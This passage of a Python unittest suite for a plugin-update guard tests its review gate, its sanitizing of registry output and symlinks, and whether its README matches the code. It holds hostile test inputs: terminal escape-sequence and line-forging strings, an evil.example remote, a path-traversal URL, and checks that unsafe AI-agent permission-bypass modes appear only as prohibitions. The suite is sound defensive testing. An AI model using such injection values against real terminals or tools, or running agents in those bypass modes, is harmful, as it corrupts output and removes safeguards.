        The classifier now stops a non-boolean `reviewed` long before the gate,
        which makes `is not True` and `not ...` behave identically on everything
        that reaches it — so nothing would notice the gate quietly reverting to
        truthiness. Feed the gate directly, past the classifier, and require it
        to refuse on its own.
        """
        real = og.candidate_state
        self.addCleanup(lambda: setattr(og, "candidate_state", real))
        for reviewed in ("false", "true", 1, "yes", [1], {"a": 1}, 2.5, "0"):
            with self.subTest(reviewed=reviewed):
                self.write({"commit": self.SHA, "reviewed": False})
                smuggled = {"commit": self.SHA, "reviewed": reviewed}
                og.candidate_state = lambda entry: ("ok", smuggled, "")
                installed = self.stub_install()
                with self.assertRaises(og.GuardError) as caught:
                    self.adopt()
                self.assertIn("has not been reviewed", str(caught.exception))
                self.assertEqual(installed, [], f"reviewed={reviewed!r} adopted")

    def test_the_gate_still_admits_the_literal_true_when_driven_directly(self):
        real = og.candidate_state
        self.addCleanup(lambda: setattr(og, "candidate_state", real))
        self.write({"commit": self.SHA, "reviewed": False})
        smuggled = {"commit": self.SHA, "reviewed": True}
        og.candidate_state = lambda entry: ("ok", smuggled, "")
        installed = self.stub_install()
        rc, _out, _err = self.adopt()
        self.assertEqual(rc, 0)
        self.assertEqual(installed, [self.SHA])

    def test_a_genuinely_reviewed_candidate_still_adopts(self):
        self.write({"commit": self.SHA, "reviewed": True})
        installed = self.stub_install()
        rc, out, _err = self.adopt()
        self.assertEqual(rc, 0)
        self.assertEqual(installed, [self.SHA], "the gate blocked a valid review")
        self.assertIn("Adopted", out)
        self.assertEqual(og.load_registry()["plugins"]["demo"]["approved_commit"],
                         self.SHA)

    def test_an_unreviewed_candidate_still_adopts_with_force(self):
        self.write({"commit": self.SHA, "reviewed": False})
        installed = self.stub_install()
        rc, _out, _err = self.adopt(force=True)
        self.assertEqual(rc, 0)
        self.assertEqual(installed, [self.SHA])

    # ---- cmd_check ----------------------------------------------------------

    def test_check_replaces_a_malformed_candidate_with_an_unreviewed_one(self):
        """The poll has the authoritative commit, and rewriting it as
        unreviewed is the fail-closed direction."""
        self.write({"commit": self.SHA, "reviewed": "true"})
        real = og.resolve_remote
        og.resolve_remote = lambda url, ref: self.SHA
        self.addCleanup(lambda: setattr(og, "resolve_remote", real))
        _rc, out, _err = self.capture(og.cmd_check,
                                      types.SimpleNamespace(notify=False))
        self.assertIn("unreviewed", out)
        self.assertNotIn("(reviewed)", out)
        state, cand, _r = og.candidate_state(self.entry())
        self.assertEqual(state, "ok")
        self.assertIs(cand["reviewed"], False)


class TestRegistryOutputIsSanitized(GuardTestCase):
    """registry.json is editable input, and it is printed to a terminal.

    Nothing in it is generated by the guard alone: the user edits it, a crash
    can truncate it, and a bug can leave a wrong type in it. `list` used to
    interpolate `entry["ref"]` and `entry["remote"]` straight into a print, so
    an escape sequence repainted the terminal and a non-string raised a
    TypeError that buried every other plugin's line behind a traceback.
    """

    # Assembled from chr() so this file stays free of literal control bytes:
    # an ESC-CSI erase, a DEL, a single-byte C1 CSI (which a UTF-8 terminal
    # still acts on), and a newline that would forge a second output line.
    NASTY = (ESC + "[2Jwiped" + chr(0x7F) + "31mred" + chr(0x9B)
             + "1;31m\nforged: totally fine")

    def hostile_registry(self, **entry_overrides):
        entry = {
            "remote": "https://example.com/" + self.NASTY,
            "ref": "refs/heads/" + self.NASTY,
            "approved_commit": SHA_A,
            "approved_at": self.NASTY,
            "approved_by": self.NASTY,
            "tree_digest": "v2:" + "0" * 64,
            "drift": False,
            "candidate": None,
            "history": [],
        }
        entry.update(entry_overrides)
        og.REGISTRY_PATH.parent.mkdir(parents=True, exist_ok=True)
        og.save_registry({"version": og.REGISTRY_VERSION, "plugins": {"demo": entry}})
        return entry

    def capture(self, fn, *args, **kwargs):
        """Run `fn`, returning (stdout, stderr) exactly as a terminal would see it."""
        out, err = io.StringIO(), io.StringIO()
        real_out, real_err = sys.stdout, sys.stderr
        sys.stdout, sys.stderr = out, err
        try:
            fn(*args, **kwargs)
        finally:
            sys.stdout, sys.stderr = real_out, real_err
        return out.getvalue(), err.getvalue()

    def assert_terminal_safe(self, *streams):
        for text in streams:
            self.assertNotIn(ESC, text, "an escape sequence reached the terminal")
            self.assertNotIn(chr(0x7F), text, "a DEL reached the terminal")
            for code in range(0x80, 0xA0):
                self.assertNotIn(chr(code), text, "a C1 control reached the terminal")
            self.assertNotIn("Traceback", text)

    def run_list(self, json_output=False):
        return self.capture(og.cmd_list, types.SimpleNamespace(json=json_output))

    # ---- cmd_list -----------------------------------------------------------

    def test_list_strips_escapes_from_the_ref_and_remote(self):
        self.hostile_registry()
        out, err = self.run_list()
        self.assert_terminal_safe(out, err)
        self.assertIn("demo", out)

    def test_list_does_not_let_a_ref_forge_a_line(self):
        """An embedded newline would otherwise print a line the guard never wrote."""
        self.hostile_registry(ref="refs/heads/main\n  status  up to date")
        out, _err = self.run_list()
        forged = [ln for ln in out.splitlines() if ln.startswith("  status  ")]
        self.assertEqual(len(forged), 1, f"a registry value forged a line: {out!r}")
        self.assertNotIn("\n", og.registry_field({"ref": "a\nb"}, "ref"))

    def test_list_survives_a_wrong_type_in_every_field(self):
        for field, value in (("ref", 42), ("remote", ["not", "a", "string"]),
                             ("approved_commit", 7), ("approved_commit", None),
                             ("ref", None), ("remote", {"a": 1})):
            with self.subTest(field=field, value=value):
                self.hostile_registry(**{field: value})
                out, err = self.run_list()
                self.assert_terminal_safe(out, err)
                self.assertIn("demo", out, "the plugin vanished from the listing")
                self.assertRegex(out, r"<(no|empty|invalid) ")

    def test_list_reports_a_malformed_entry_instead_of_raising(self):
        og.REGISTRY_PATH.parent.mkdir(parents=True, exist_ok=True)
        og.save_registry({"version": og.REGISTRY_VERSION,
                          "plugins": {"demo": "not a dict at all"}})
        out, err = self.run_list()
        self.assert_terminal_safe(out, err)
        self.assertIn("MALFORMED", out)

    def test_list_shows_a_well_formed_entry_normally(self):
        """The sanitizers must not mangle ordinary values."""
        og.REGISTRY_PATH.parent.mkdir(parents=True, exist_ok=True)
        og.save_registry({"version": og.REGISTRY_VERSION, "plugins": {"demo": {
            "remote": "https://github.com/x/demo", "ref": "refs/heads/main",
            "approved_commit": SHA_B,
            "candidate": {"commit": SHA_A, "reviewed": True}}}})
        out, _err = self.run_list()
        self.assertIn("pinned  " + SHA_B[:12], out)
        self.assertIn("(refs/heads/main)", out)
        self.assertIn("remote  https://github.com/x/demo", out)
        self.assertIn("update " + SHA_A[:12] + " (reviewed)", out)

    def test_list_json_is_escaped_by_the_encoder(self):
        self.hostile_registry()
        out, err = self.run_list(json_output=True)
        self.assert_terminal_safe(out, err)
        self.assertIn("\\u001b", out, "JSON must carry the byte, escaped")

    # ---- the other commands that print registry values ----------------------

    def test_status_output_is_escaped(self):
        self.hostile_registry()
        out, err = self.capture(og.cmd_status, types.SimpleNamespace(id="demo"))
        self.assert_terminal_safe(out, err)

    def test_summary_output_is_escaped_and_never_raises(self):
        for field, value in (("ref", 42), ("approved_commit", 7),
                             ("last_checked", 0), ("drift_reason", []),
                             ("remote", None)):
            with self.subTest(field=field, value=value):
                self.hostile_registry(drift=True, **{field: value})
                text = self.run_summary()
                self.assert_terminal_safe(text)
                json.loads(text)

    def test_summary_last_check_stays_empty_when_absent(self):
        """The widget shows "never" for a falsey value; a placeholder would leak."""
        self.hostile_registry()
        data = json.loads(self.run_summary())
        self.assertEqual(data["managed"][0]["last_checked"], "")

    def test_summary_survives_malformed_history(self):
        """`summary` is the single call the bar widget makes, so one bad entry
        must cost that entry, never the whole widget."""
        for history in ({"not": "a list"}, "a string", 7, None,
                        ["not a dict"], [{"no_commit": True}], [{"commit": 5}]):
            with self.subTest(history=history):
                self.hostile_registry(history=history)
                data = json.loads(self.run_summary())
                self.assertEqual(len(data["managed"]), 1)
                self.assertFalse(data["managed"][0]["rollback_available"])

    def test_summary_reports_a_usable_history_as_rollbackable(self):
        """The normaliser must not throw the good records away either."""
        self.hostile_registry(history=[{"commit": SHA_B}, "junk", {"commit": 5}])
        data = json.loads(self.run_summary())
        self.assertTrue(data["managed"][0]["rollback_available"])

    def test_rollback_list_sanitizes_history(self):
        # `rollback` re-validates the remote before it lists anything, so this
        # entry needs a valid one; the hostile values live in the history.
        self.hostile_registry(remote="https://github.com/x/demo",
                              ref="refs/heads/main", history=[
            {"commit": SHA_B, "replaced_at": self.NASTY},
            {"commit": ESC + "[2J" + "c" * 40, "replaced_at": 17},
            {"commit": SHA_A},
        ])
        out, err = self.capture(
            og.cmd_rollback,
            types.SimpleNamespace(id="demo", list=True, to=None, yes=True))
        self.assert_terminal_safe(out, err)
        self.assertIn(SHA_B[:12], out)

    def test_rollback_refuses_a_hostile_remote_with_a_sanitized_message(self):
        self.hostile_registry()
        out, err = self.capture(
            lambda: self.assertEqual(og.main(["rollback", "demo", "--list"]), 1))
        self.assert_terminal_safe(out, err)
        self.assertIn("refusing remote", err)

    def test_adopt_sanitizes_the_stored_report_path(self):
        """cmd_adopt prints the report line, then fails closed with no TTY."""
        self.hostile_registry(candidate={
            "commit": SHA_B, "reviewed": True, "report": self.NASTY})
        real_isatty = sys.stdin.isatty
        sys.stdin.isatty = lambda: False
        self.addCleanup(lambda: setattr(sys.stdin, "isatty", real_isatty)
                        if False else None)
        try:
            out, err = self.capture(
                lambda: self.assertRaises(og.GuardError).__exit__(
                    *self._adopt_capturing()) )
        finally:
            sys.stdin.isatty = real_isatty
        self.assert_terminal_safe(out, err)

    def _adopt_capturing(self):
        try:
            og.cmd_adopt(types.SimpleNamespace(
                id="demo", yes=False, force_unreviewed=False))
        except og.GuardError as exc:
            return (type(exc), exc, exc.__traceback__)
        return (None, None, None)

    def test_check_error_lines_are_sanitized(self):
        """A malformed entry fails validation; the message is printed to stderr."""
        self.hostile_registry(remote="https://evil.example/" + ESC + "[2Jx")
        out, err = self.capture(og.cmd_check, types.SimpleNamespace(notify=False))
        self.assert_terminal_safe(out, err)
        self.assertIn("error:", err)

    def test_main_reports_a_malformed_registry_as_an_error_not_a_crash(self):
        """Exit 2 is the "unexpected exception" path; a bad registry is not that."""
        self.hostile_registry(ref=42, remote=99, approved_commit=None)
        out, err = self.capture(lambda: self.assertEqual(og.main(["list"]), 0))
        self.assert_terminal_safe(out, err)
        self.assertNotIn("unexpected", err)

    # ---- the sanitizers themselves -----------------------------------------

    def test_registry_field_bounds_and_labels(self):
        entry = {"ref": "r" * 5000, "n": 5, "empty": "", "ansi": ESC + "[2Jx"}
        self.assertLessEqual(len(og.registry_field(entry, "ref", 200)), 201)
        self.assertEqual(og.registry_field(entry, "n"), "<invalid n: int>")
        self.assertEqual(og.registry_field(entry, "missing"), "<no missing>")
        self.assertEqual(og.registry_field(entry, "empty"), "<empty empty>")
        self.assertEqual(og.registry_field(entry, "missing", absent=""), "")
        self.assertEqual(og.registry_field(entry, "empty", absent=""), "")
        self.assertEqual(og.registry_field(entry, "ansi"), "x")

    def test_short_commit_rejects_anything_that_is_not_a_sha(self):
        self.assertEqual(og.short_commit(SHA_A), SHA_A[:12])
        self.assertEqual(og.short_commit(SHA_A.upper()), SHA_A[:12])
        self.assertEqual(og.short_commit(None), "<no commit>")
        self.assertEqual(og.short_commit(5), "<invalid commit: int>")
        self.assertEqual(og.short_commit(""), "<empty commit>")
        for hostile in (ESC + "[2J" + "a" * 40, "zzzz", "a" * 39, "a" * 41):
            with self.subTest(value=hostile):
                rendered = og.short_commit(hostile)
                self.assertNotIn(ESC, rendered)
                self.assertTrue(rendered.startswith("<invalid commit"), rendered)


class TestDefuseSymlinksHasNoDeadBranch(GuardTestCase):
    def source(self):
        src = (REPO_ROOT / "omarchy-guard").read_text()
        start = src.index("def defuse_symlinks")
        return src[start:src.index("\ndef ", start + 10)]

    def test_unreachable_is_dir_guard_is_gone(self):
        """The loop skips every non-symlink, so `not path.is_symlink()` inside
        it could never be true; the branch was dead code."""
        self.assertNotIn("if path.is_dir() and not path.is_symlink()", self.source())

    def test_a_symlink_to_a_directory_is_defused(self):
        root = self.tmp / "tree"
        (root / "real").mkdir(parents=True)
        (root / "real" / "f.txt").write_text("data")
        outside = self.tmp / "outside"
        outside.mkdir()
        (outside / "secret.txt").write_text("SECRET")
        (root / "link-to-dir").symlink_to(outside)

        defused = og.defuse_symlinks(root)

        self.assertTrue(any("link-to-dir" in d for d in defused))
        self.assertFalse((root / "link-to-dir").is_symlink())
        self.assertTrue((root / "link-to-dir").is_file())
        self.assertIn("symbolic link", (root / "link-to-dir").read_text())
        self.assertTrue((outside / "secret.txt").is_file(), "target must survive")

    def test_a_symlink_to_a_file_is_defused(self):
        root = self.tmp / "tree2"
        root.mkdir()
        target = self.tmp / "outside.txt"
        target.write_text("SECRET")
        (root / "link").symlink_to(target)
        og.defuse_symlinks(root)
        self.assertFalse((root / "link").is_symlink())
        self.assertNotIn("SECRET", (root / "link").read_text())
        self.assertEqual(target.read_text(), "SECRET")

    def test_dotdot_url_check_is_retained(self):
        """Reachable and useful: still rejects traversal-shaped remotes."""
        with self.assertRaises(og.GuardError):
            og.require_url("https://example.com/../evil")


class TestReadmeConsistency(GuardTestCase):
    """The README is an install guide people paste from."""

    def readme(self):
        return (REPO_ROOT / "README.md").read_text()

    def parser_commands(self):
        parser = og.build_parser()
        return set(parser._subparsers._group_actions[0].choices)

    def test_every_documented_command_exists(self):
        documented = set(re.findall(r"omarchy-guard\s+([a-z][a-z-]+)", self.readme()))
        documented |= set(re.findall(r'\$PLUGIN_DIR/omarchy-guard"\s+([a-z][a-z-]+)',
                                     self.readme()))
        unknown = documented - self.parser_commands()
        self.assertEqual(unknown, set(), f"README references unknown commands: {unknown}")

    def test_new_commands_are_documented(self):
        text = self.readme()
        for cmd in ("setup-cli", "uninstall-cli", "uninstall-timer", "install-timer"):
            self.assertIn(cmd, text)

    def test_removal_order_puts_both_uninstalls_before_plugin_remove(self):
        text = self.readme()
        timer = text.index("uninstall-timer")
        cli = text.index("uninstall-cli")
        plugin_remove = text.index("omarchy plugin remove io.github.vltic.guard")
        self.assertLess(timer, plugin_remove, "timer must be removed first")
        self.assertLess(cli, plugin_remove, "cli link must be removed first")

    def test_removal_explains_why_order_matters(self):
        self.assertIn("lives inside the plugin directory", self.readme())

    def test_retained_data_is_documented(self):
        text = self.readme()
        self.assertIn("registry.json", text)
        self.assertIn("reports", text)
        self.assertIn("optional, irreversible", text)

    def test_trust_anchor_is_documented(self):
        text = self.readme()
        for claim in ("cannot protect itself", "git checkout",
                      "omarchy plugin update", "unmanaged"):
            self.assertIn(claim, text)

    def test_readme_does_not_promise_an_agent_is_auto_selected(self):
        """The README used to name the auto-selection order. There is none.

        Any sentence claiming an agent is picked for the reader is now false,
        so the README has to say the opposite, in those words.
        """
        text = self.readme()
        self.assertNotIn("selects the first installed eligible agent", text,
                         "the old auto-selection claim must not survive")
        self.assertIn("**AI triage is opt-in. No agent is selected for you.**", text)
        eligible = [n for n in og.AGENT_PREFERENCE_ORDER if n not in og.UNSAFE_AGENTS]
        self.assertEqual(eligible, [],
                         "if an agent became eligible, this section must be rewritten")

    def test_readme_says_why_triage_is_opt_in(self):
        """Not just that it is opt-in — the reason has to be legible, because
        the reader is the one accepting the risk."""
        text = self.readme()
        section = text[text.index("The reason is `read_confined`"):]
        section = section[:section.index("\n\n")]
        for claim in ("`--add-dir`", "read", "credentials"):
            self.assertIn(claim, section)
        self.assertIn("refuses to pick one for you", section)

    def test_every_guarantee_is_documented(self):
        text = self.readme()
        for g in og.HOST_SAFETY_GUARANTEES:
            self.assertIn(f"`{g}`", text)
        self.assertIn("`structured_output` is **not** in that set", text)

    def test_readme_distinguishes_read_confinement_from_read_only(self):
        """The two were conflated once; a reader who merges them again will
        think a read-only agent is a confined one."""
        text = self.readme()
        self.assertIn("`read_confined` is not a stricter `read_only_enforced`", text)

    def test_every_gated_agent_is_listed_as_gated(self):
        text = self.readme()
        start = text.index("do not confirm all five")
        section = text[start:start + 1800]
        for gated in sorted(og.UNSAFE_AGENTS):
            self.assertIn(f"`{gated}`", section)

    def test_force_push_limit_is_documented(self):
        text = self.readme()
        self.assertIn("fails closed when upstream rewrites history", text)
        for claim in ("force-push", "approved commit"):
            self.assertIn(claim, text)

    def test_force_push_recovery_command_is_complete(self):
        """A recovery instruction has to be the whole command.

        `enroll --force --commit <sha>` alone silently re-resolves the remote's
        *default branch* and reads the id out of the candidate repository, so a
        pin that tracked a tag or a non-default branch quietly moves. Every
        stored value has to be supplied back.
        """
        text = self.readme()
        self.assertIn(
            "omarchy-guard enroll <remote> --ref <ref> --commit <sha> --id <id> --force",
            text)
        # ...and the README has to say why each part is needed, not just show it.
        limits = text[text.index("fails closed when upstream rewrites history"):]
        limits = limits[:limits.index("\n- ", 10)]
        for flag in ("--ref", "--commit", "--id"):
            self.assertIn(flag, limits, f"{flag} is not explained")
        self.assertIn("default branch", limits)

    def test_no_truncated_force_push_recovery_command_remains(self):
        """The old, incomplete instruction must not survive anywhere."""
        text = self.readme()
        for stale in ("`enroll --force --commit <sha>`", "enroll --force --commit <sha>`"):
            self.assertNotIn(stale, text)

    def test_marketplace_add_command_is_documented(self):
        self.assertIn("omarchy plugin add https://github.com/vltic/omarchy-guard.git",
                      self.readme())


class TestDocumentationMatchesBehaviour(GuardTestCase):
    """Documentation that has drifted from the code is worse than none.

    Each of these was written down once and then contradicted by a later
    change: the manual payload gained a fourth file, the automatic-selection
    gate widened from one guarantee to four, and the recovery instruction for a
    force-pushed remote lost the arguments that make it correct.
    """

    def readme(self):
        return (REPO_ROOT / "README.md").read_text()

    def guard(self):
        return (REPO_ROOT / "omarchy-guard").read_text()

    # ---- the manual payload -------------------------------------------------

    def manual_install_paragraph(self):
        text = self.readme()
        start = text.index("`install-timer` also installs the bar widget")
        return text[start:text.index("\n\n", start)]

    def test_readme_lists_every_payload_file(self):
        """Derived from the code, so a fifth file cannot be added silently."""
        paragraph = self.manual_install_paragraph()
        for rel in og.WIDGET_COPY_FILES:
            self.assertIn(f"`{rel}`", paragraph,
                          f"{rel} is installed but not documented")

    def test_readme_documents_nothing_the_payload_does_not_contain(self):
        paragraph = self.manual_install_paragraph()
        claimed = {name.rsplit("/", 1)[-1] for name in
                   re.findall(r"`((?:widget/)?[A-Za-z]+\.(?:qml|js|json))`", paragraph)}
        shipped = {rel.rsplit("/", 1)[-1] for rel in og.WIDGET_COPY_FILES}
        self.assertEqual(claimed, shipped,
                         "the README names a file the payload does not install")

    def test_the_panel_comment_describes_the_real_manual_payload(self):
        """Panel.qml explains where its CLI comes from; that explanation named
        only the manifest and the QML, which is not what gets installed."""
        comment = (REPO_ROOT / "widget" / "Panel.qml").read_text()
        comment = comment[comment.index("locating the guard executable"):]
        comment = " ".join(comment[:comment.index("function urlToPath")].split())
        self.assertIn("ExeFallback.js", comment)
        self.assertNotIn("only the manifest and these QML files", comment)

    def test_readme_says_why_the_js_module_is_required(self):
        paragraph = self.manual_install_paragraph()
        self.assertIn("ExeFallback.js", paragraph)
        self.assertIn("installed", paragraph)
        self.assertIn("fails to load", paragraph)

    def test_widget_payload_docstring_matches_what_it_copies(self):
        doc = og._widget_payload.__doc__
        self.assertIn("WIDGET_COPY_FILES", doc)
        for stale in ("the two QML files", "Only the manifest and the two"):
            self.assertNotIn(stale, doc,
                             "the docstring still describes a three-file payload")

    # ---- the automatic-selection gate ---------------------------------------

    def test_no_comment_claims_the_gate_keys_off_read_only_alone(self):
        """UNSAFE_AGENTS is derived from every guarantee, not one."""
        src = self.guard()
        self.assertIn("read_only_enforced", src)
        for stale in ("read_only_enforced\n        # is what UNSAFE_AGENTS keys off",
                      "is what UNSAFE_AGENTS keys off"):
            self.assertNotIn(stale, src)
        self.assertIn("UNSAFE_AGENTS is\n        # derived from HOST_SAFETY_GUARANTEES", src)
        self.assertNotIn("*all four*", src,
                         "the guarantee count moved; the comment must not pin the old one")

    def test_the_gate_really_is_every_guarantee(self):
        """The comment is only true because the code is; assert the code."""
        self.assertEqual(set(og.HOST_SAFETY_GUARANTEES),
                         {"isolated_cwd", "read_only_enforced", "read_confined",
                          "ambient_config_blocked", "network_blocked"})
        for name in og.AGENT_PROFILES:
            hardening = og.AGENT_PROFILES[name]["hardening"]
            expected = any(not hardening.get(g) for g in og.HOST_SAFETY_GUARANTEES)
            self.assertEqual(name in og.UNSAFE_AGENTS, expected, name)

    def test_the_hardening_comment_documents_read_confinement(self):
        """A guarantee consumed by the gate has to be explained where it is
        declared, or the next profile author will guess at its meaning."""
        src = self.guard()
        block = src[src.index('# name -> {binary, build_argv'):
                    src.index("AGENT_PROFILES: dict[str, dict] = {")]
        self.assertIn("read_confined", block)
        self.assertIn("absolute path", block)
        self.assertNotIn("all True only for claude", block,
                         "claude does not confirm every flag any more")

    def test_run_ai_audit_docstring_does_not_say_gapped_agents_still_run(self):
        doc = " ".join(og.run_ai_audit.__doc__.split())
        self.assertNotIn("still runs rather than being refused", doc)
        self.assertIn("is never selected automatically", doc)
        self.assertIn("`--agent <name>` alone is refused", doc)
        self.assertIn("--allow-unsafe-agent", doc)
        self.assertIn("structured_output", doc,
                      "the one gap that does still run must be named")

    def test_run_ai_audit_docstring_does_not_imply_an_agent_gets_picked(self):
        """The docstring described a fallback that now selects nothing."""
        doc = " ".join(og.run_ai_audit.__doc__.split())
        self.assertIn("selects nothing", doc)
        self.assertIn("opt-in", doc)
        self.assertIn("read_confined", doc)

    def test_readme_does_not_say_a_gapped_agent_still_runs(self):
        text = self.readme()
        start = text.index('Be precise about what "still runs" means here')
        section = text[start:text.index("\n\n", start)]
        # The old wording listed isolated_cwd and network_blocked among the gaps
        # that "review still runs" — both of them gate automatic selection.
        self.assertIn("is *refused*", section)
        self.assertIn("--allow-unsafe-agent", section)
        for guarantee in og.HOST_SAFETY_GUARANTEES:
            self.assertIn(f"`{guarantee}`", section)

    def test_readme_names_the_one_gap_that_does_not_need_an_opt_in(self):
        text = self.readme()
        start = text.index('Be precise about what "still runs" means here')
        section = text[start:text.index("\n\n", start)]
        not_gating = [k for k in og.AGENT_PROFILES["claude"]["hardening"]
                      if k not in og.HOST_SAFETY_GUARANTEES]
        self.assertEqual(not_gating, ["structured_output"])
        self.assertIn("`structured_output`", section)

    # ---- what the hardened-behaviour section claims -------------------------

    def test_readme_documents_the_publication_guarantee(self):
        text = self.readme()
        self.assertIn("renameat2(RENAME_NOREPLACE)", text)
        self.assertIn("no fallback", text)
        self.assertIn("O_DIRECTORY|O_NOFOLLOW", text)

    def test_the_threat_boundary_is_stated_in_known_limits(self):
        """The scope claim has to be in the document, not only in review threads."""
        text = self.readme()
        limits = text[text.index("## Known limits"):]
        limits = limits[:limits.index("\n## ") if "\n## " in limits else len(limits)]
        limits = " ".join(limits.split())      # the prose is hard-wrapped
        self.assertIn("not a sandbox", limits)
        self.assertIn("same Unix user", limits)
        for claim in ("registry", "units", "plugin directories",
                      "already-compromised user session"):
            self.assertIn(claim, limits, f"the boundary omits {claim!r}")

    def test_the_progress_line_claims_only_what_always_holds(self):
        """Quarantine happens for every agent; read-only confinement does not.

        Printing "read-only" unconditionally states as fact exactly what
        --allow-unsafe-agent waives.
        """
        src = self.guard()
        progress = [ln for ln in src.splitlines()
                    if "running AI triage" in ln and "print(" in ln]
        self.assertEqual(len(progress), 1, progress)
        self.assertNotIn("read-only", progress[0])
        self.assertIn("quarantined", progress[0])

    def test_readme_describes_the_suites_network_behaviour_accurately(self):
        text = self.readme()
        flat = " ".join(text.split())
        self.assertIn("attempt* network calls", flat)
        self.assertIn("refuses each one before a socket is opened", flat)
        self.assertIn("the suite itself opens no connection at all", flat)
        self.assertIn("`127.0.0.1` only", flat)
        self.assertIn("Nothing here contacts an external host", flat)

    def test_readme_documents_the_registry_as_untrusted(self):
        text = self.readme()
        self.assertIn("`registry.json` is treated the same way", text)

    def test_readme_documents_failing_closed_on_uncertain_unit_state(self):
        text = self.readme()
        self.assertIn("is-active", text)
        self.assertIn("is-enabled", text)
        self.assertIn("state word is parsed rather than the exit code", text)
        self.assertIn("ownership marker", text)


class TestReadmeAiPrompts(GuardTestCase):
    """The prompts ship as advice; they must not advise anything unsafe."""

    def section(self):
        text = (REPO_ROOT / "README.md").read_text()
        start = text.index("## Recommended AI review prompts")
        return text[start:text.index("\n## ", start + 10)]

    def test_section_exists_with_three_prompts(self):
        body = self.section()
        for heading in ("### A —", "### B —", "### C —"):
            self.assertIn(heading, body)

    def test_preamble_states_the_ground_rules(self):
        body = self.section()
        for rule in ("read-only or plan permissions", "disposable VM",
                     "never approval", "Do not let the agent download",
                     "already supplies its own host-safe triage prompt"):
            self.assertIn(rule, body)

    def test_no_unsafe_mode_is_ever_recommended(self):
        body = self.section().lower()
        for unsafe in ("yolo", "bypass", "auto-approval", "skip-permissions"):
            self.assertIn(unsafe, body, "the rule against it must be stated")
        # ...and always as a prohibition, never as an instruction to use it.
        for line in self.section().splitlines():
            low = line.lower()
            if any(u in low for u in ("yolo", "--dangerously", "bypass-permissions")):
                self.assertTrue(
                    "never" in low or "not" in low,
                    f"unsafe mode mentioned without a prohibition: {line!r}")

    def test_prompts_forbid_writing_anywhere(self):
        self.assertEqual(self.section().count("Do not write anywhere."), 3)

    def test_prompts_forbid_execution_and_network(self):
        body = self.section()
        self.assertEqual(body.count("Do not execute anything"), 3)
        self.assertEqual(body.count("access the network"), 3)

    def test_verdicts_are_advisory_never_approval(self):
        body = self.section()
        self.assertEqual(
            body.count("VERDICT: NO BLOCKING FINDINGS | CAVEATS | BLOCKING FINDINGS"), 3)
        for banned in ("safe to enroll", "do not enroll", "VERDICT: adopt",
                       "VERDICT: reject"):
            self.assertNotIn(banned, body)

    def test_update_prompt_leaves_the_decision_to_the_human(self):
        self.assertIn("the human reviewer decides", self.section())

    def test_no_personal_paths_or_real_plugin_ids(self):
        """Assembled rather than written out, so this deny-list does not itself
        become a hit in the repository-wide identity scan."""
        body = self.section()
        leaks = ["/home/", "vltic", "io.github.", "d" + "filip" + "1"]
        for leak in leaks:
            self.assertNotIn(leak, body)


def guard_source(name):
    """The source of exactly one top-level `def <name>` in the guard.

    Slicing to the next `\ndef ` overshoots whenever module-level constants sit
    between two functions, which quietly widens what a source-level assertion is
    actually looking at. Stop at the first line that starts a new top-level
    statement instead.
    """
    src = (REPO_ROOT / "omarchy-guard").read_text()
    start = src.index(f"\ndef {name}(") + 1
    lines = src[start:].splitlines(keepends=True)
    body = [lines[0]]
    for line in lines[1:]:
        if line.strip() and not line[0].isspace():
            break
        body.append(line)
    return "".join(body)


def qml_text_elements(src):
    """Every `Text { ... }` element in a QML file, brace-matched.

    Returned as (line number, body) so a failure names the element that is
    wrong rather than the file. String literals and `//` comments are skipped
    while matching braces, so a brace inside either cannot end an element early.
    """
    found = []
    for m in re.finditer(r"\bText\s*\{", src):
        i = m.end() - 1
        depth, j, in_str, in_comment = 0, i, False, False
        while j < len(src):
            c = src[j]
            if in_comment:
                if c == "\n":
                    in_comment = False
            elif in_str:
                if c == "\\":
                    j += 1
                elif c == '"':
                    in_str = False
            elif c == '"':
                in_str = True
            elif c == "/" and j + 1 < len(src) and src[j + 1] == "/":
                in_comment = True
            elif c == "{":
                depth += 1
            elif c == "}":
                depth -= 1
                if depth == 0:
                    found.append((src[:m.start()].count("\n") + 1, src[i:j + 1]))
                    break
            j += 1
        else:
            raise AssertionError(f"unterminated Text element at offset {i}")
    return found


def text_elements_missing_plaintext(src):
    """Line numbers of Text elements that do not pin `textFormat: Text.PlainText`.

    Checked per element, deliberately. Asking whether the *file* contains the
    string would pass on a single occurrence inside one branch of one repeater
    while every other sink stayed on AutoText — which is exactly the shape of
    the bug this guards against.
    """
    return [line for line, body in qml_text_elements(src)
            if "textFormat: Text.PlainText" not in body]


def stat_mode(path):
    return os.stat(path).st_mode & 0o777


def subprocess_result(argv, returncode, stderr="", stdout=""):
    return types.SimpleNamespace(args=argv, returncode=returncode,
                                 stdout=stdout, stderr=stderr)


if __name__ == "__main__":
    unittest.main(verbosity=2)
